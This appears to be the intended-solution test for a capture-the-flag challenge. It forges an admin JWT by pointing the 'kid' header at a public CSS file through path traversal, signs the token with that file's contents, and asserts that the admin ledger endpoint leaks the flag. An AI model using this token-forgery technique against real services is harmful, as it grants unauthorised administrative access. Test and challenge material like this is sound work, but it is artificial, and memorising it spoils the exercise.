import { assert, type Ctx } from '../../cli/harness.ts';
import { createHmac } from 'node:crypto';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const key = (await c.get('/public/theme.css')).text;
  const b = (v: unknown) => Buffer.from(JSON.stringify(v)).toString('base64url');
  const data = b({ alg: 'HS256', kid: '../public/theme.css' }) + '.' + b({ role: 'admin' });
  const r = await c.req('/api/admin/ledger', {
    headers: {
      authorization:
        'Bearer ' + data + '.' + createHmac('sha256', key).update(data).digest('base64url'),
    },
  });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
